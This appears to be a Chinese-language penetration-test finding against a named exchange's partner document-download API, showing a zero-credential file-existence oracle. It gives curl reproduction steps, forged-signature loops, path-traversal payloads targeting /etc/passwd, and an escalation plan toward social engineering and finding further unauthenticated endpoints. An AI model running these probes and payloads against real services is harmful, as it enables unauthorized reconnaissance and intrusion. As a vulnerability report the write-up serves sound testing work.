# a-exchage /api/partner/document-download/{filename}：零凭据伙伴文档存在性 oracle

> 归类：auth-validate control —— 未登记端点漏挂 Bearer 鉴权，鉴权退化为 query 参数签名
> 严重度：medium —— 仅「文件存在性枚举」，**不含内容读取**
> 边界：签名密码学校验真实生效（13 种伪造全 403，无一次 200），不得升级为「零凭据任意文档读取」

## 一句话结论

`GET /api/partner/document-download/{filename}?expires=<int>&signature=<64-hex>` **不在** openapi.json 的 130 路径 / 138 操作鉴权矩阵内，且**零凭据**可达业务层：`expires` 只校验整型、`signature` 只校验 `[a-f0-9]{64}` 格式，**文件查找发生在签名密码学校验之前**。因此同一把假签名下：

- 文件真实存在 → `403 / 171B {"error":{"code":"download_link_expired",...}}`
- 文件不存在   → `404 / 92B  {"error":{"code":"document_not_found",...}}`

构成稳定二分，即零凭据任意伙伴文档名的存在性 oracle。真实文件名可从同样零凭据可读的 `/api/merchant/docs` 直接取得。

## 前置条件

- API 域公网可达（本例 nginx/1.24.0 (Ubuntu) + FastAPI/uvicorn，HTTP/2）。
- **零账号、零 Cookie、零 Authorization、零 Telegram initData、零 Merchant API Key**。
- `signature` 只需满足 `[a-f0-9]{64}` 即可通过参数校验，任意值均可（不要大写，大写命中 `string_pattern_mismatch`）。
- 通道铁律：`curl -sS -k --noproxy '*'` 直连；走平台 mitm 代理会改写 content-length / TLS 中断 → 全阴性假结论。串行 2–3s，只做点值抽样。
- 桌面 Chrome UA。

## 步骤 0：阴性基线（必做）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H='https://api.<target>'

curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' "$H/api/zzz-random-9f3a"
```

本实例观测：

```
[404 22B] {"detail":"Not Found"}
```

要点：随机路由是 **404 / 22B 的 JSON**，且不会返回 405/422。这一步用来区分「路由不存在」与「路由存在但参数校验失败」。

## 步骤 1：证明端点存在且鉴权已退化

```bash
# 无 Authorization 头
curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/api/partner/document-download/test.pdf"

# 同一时刻的同前缀对照路由（应当要 Bearer）
curl -sS -k --noproxy '*' -A "$UA" -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/api/partner/documents/test.pdf"
```

本实例观测：

```
[422 212B] {"error":{"code":"validation_error","details":{"fields":[
             {"field":"query.expires","type":"missing"},
             {"field":"query.signature","type":"missing"}]}}}
[401  95B] {"error":{"code":"token_missing"}}
```

判据：**422 而不是 401** ⇒ 该路由未挂 Bearer 鉴权中间件，鉴权退化为 query 签名；同前缀对照路由 401 证明不是全站免鉴权。

参数 schema 实测（进一步证明「鉴权在参数之后」）：

| 输入 | 结果 |
|---|---|
| `expires=-1` | 422 `greater_than_equal` |
| `expires=abc` | 422 `int_parsing` |
| `signature` 长度 10 / 32 / 63 | 422 `string_too_short` |
| `signature` 长度 128 | 422 `string_too_long` |
| `signature` 64 位大写 | 422 `string_pattern_mismatch` |

只有「整型 expires + `[a-f0-9]{64}` 签名」才能进入业务层 ⇒ 没有 session/Bearer，只有 query 签名。

## 步骤 2：零凭据取真实文件名候选

```bash
curl -sS -k --noproxy '*' -A "$UA" "$H/api/merchant/docs" -o docs.html
wc -c docs.html; sed -n '16p' docs.html
```

本实例观测：`200 / 32237B`，第 16 行为「Скачайте три файла: `A-EXCHANGE-API.md` … `a-exchange-openapi.json` … `a-exchange-node.mjs`」。

> 这一步本身也是零凭据面（商户文档索引），给 oracle 提供已知阳性样本，避免只用瞎猜名得出全 404 的假结论。

## 步骤 3：存在性 oracle（同一假签名，只改 filename）

```bash
S=$(printf 'a%.0s' $(seq 1 64))
for f in A-EXCHANGE-API.md a-exchange-openapi.json a-exchange-node.mjs \
         totally-not-a-doc-zzz.pdf A-EXCHANGE-API.MD a-exchange-openapi.json.bak ; do
  printf '%-32s ' "$f"
  curl -sS -k --noproxy '*' -A "$UA" -o /dev/null -w '%{http_code} %{size_download}B\n' \
    "$H/api/partner/document-download/$f?expires=9999999999&signature=$S"
  sleep 2
done
```

本实例观测：

```
A-EXCHANGE-API.md           403 171B   ← download_link_expired（存在）
a-exchange-openapi.json     403 171B   ← 存在
a-exchange-node.mjs         403 171B   ← 存在
totally-not-a-doc-zzz.pdf   404  92B   ← document_not_found（不存在）
A-EXCHANGE-API.MD           404  92B   ← 文件名大小写敏感
a-exchange-openapi.json.bak 404  92B
```

另 60+ 个常见猜测名（`1.pdf` / `document.pdf` / `passport.pdf` / `kyc.pdf` / `contract.pdf` / `openapi.json` / `postman_collection.json` / `README.md` / `example.py` …）全部 404/92B —— 说明 oracle 不误报，且真实文件集很小。

## 步骤 4：证明签名密码学校验真实存在（防止夸大定级）

对同一存在的文件名，用 13 种伪造构造打一轮，`expires` 取 1 / 12 / 1790000000 / 1900000000 / 9999999999：

```
sha256(f+expires) / sha256(f:expires) / sha256(expires:f) / sha256(f) / sha256(全路径+f+expires)
HMAC-SHA256(f:expires)、HMAC-SHA256(expires:f)，key ∈ {"", "secret", "a-exchange"}
```

本实例观测：**全部 403 `download_link_expired`，无一次 200、无任何 PDF/图片字节**。

结论：签名校验真实生效，漏洞只到「存在性枚举」，不能说成「零凭据任意文档读取」。

## 步骤 5：路径遍历判死（避免重复试）

```
filename = ../  |  ..%2F..%2Fetc%2Fpasswd  |  %2e%2e%2f…  |  ..%252F..%252Fetc%252Fpasswd
         |  ..%5C..%5Cetc%5Cpasswd  |  %2Fetc%2Fpasswd  |  ....//....//etc/passwd
```

本实例观测：`404/22B {"detail":"Not Found"}`（路由不匹配，`/` 不进 `{filename}`）或 `404/92B document_not_found`（退化为普通名查库）；`%00` 被 nginx 挡为 `400/166B`；65 字符文件名 → `422 path.filename string_too_long`（说明文件名有长度上限，越不出文档目录）。

## 判据速查

| 观测 | 结论 |
|---|---|
| 随机路由 404 / 22B `{"detail":"Not Found"}` | 阴性基线成立，可用于区分路由不存在 |
| 本端点无 Authorization → **422** validation_error（缺 query.expires/signature） | 路由存在且未挂 Bearer 鉴权，鉴权退化为 query 签名 |
| 同前缀 `/api/partner/documents/test.pdf` → 401 token_missing | 排除「全站免鉴权」，确认是单端点漏挂 |
| 假签名 + 真实文件名 → 403 / 171B `download_link_expired` | 文件存在，且**查找先于验签** |
| 假签名 + 不存在文件名 → 404 / 92B `document_not_found` | 文件不存在 |
| 13 种伪造签名全 403、无 200 | 签名密码学有效，仅枚举面，不是任意文件读取 |
| `../` / `..%2F` / `%00` 全部 404 / 400 | 路径遍历不可行 |

## 常见失败原因（按排查顺序）

1. **走了代理** → 响应被改写 / TLS 中断，全 000 或长度异常。必须 `--noproxy '*'`（Python 用 `requests(trust_env=False, proxies={})`）。
2. **没带 expires + signature 就下结论「404 不存在」** → 该端点对缺参返回 422，不是路由不存在；先把 422 打出来再谈 oracle。
3. **`signature` 用了大写或非 hex** → 422 `string_pattern_mismatch`，误判为端点不可用。用 64 个小写 `a`。
4. **`expires` 传 0 或负数** → 422 `greater_than_equal`；传字符串 → 422 `int_parsing`。用 9999999999。
5. **文件名全用猜测名** → 全 404/92B 就以为不可枚举。先从 `/api/merchant/docs` 取真实名做阳性对照。
6. **把 403 当成「被拒=不可用」** → 这里 403 恰恰是「文件存在」的阳性信号，必须看 `error.code`（`download_link_expired` vs `document_not_found`）而不是只看状态码。
7. **拿 `/app/package.json`、`/app/.env` 的 200 当泄露** → 该 SPA 是 fallback，任何 `/app/*` 未命中路径都返回首页 724B（md5 相同），不是文件泄露。

## 危害边界与升级路径

- 已实证：零凭据枚举伙伴文档名（存在/不存在二分），可离线批量筛文档名，为后续社工/口令面/供应链文档挖掘提供精确打击面；同时暴露「未登记端点不在 openapi 鉴权矩阵内」这一系统性缺口 —— 应回头用 bundle 里的 `kC()` 等调用点对照 openapi.json，找其它未登记端点。
- 未实证：文档内容读取（13 种伪造签名全 403）；路径遍历；Bearer 绕过。
- 若要继续：优先在 bundle（`/app/assets/index-*.js`）里 grep 全部 `/api/` 字面量，与 openapi.json 的 130 路径做差集，逐个测「无 Authorization 时是 422/200 还是 401」——本漏洞正是这样被发现的。

## 脱敏说明

- 本文所有 `signature` 均为全 `a` 的假值，非真实签名；无真实凭据。
- 命中的三个文档名是产品公开文档名（同站 `/api/merchant/docs` 零凭据可读），不构成凭据。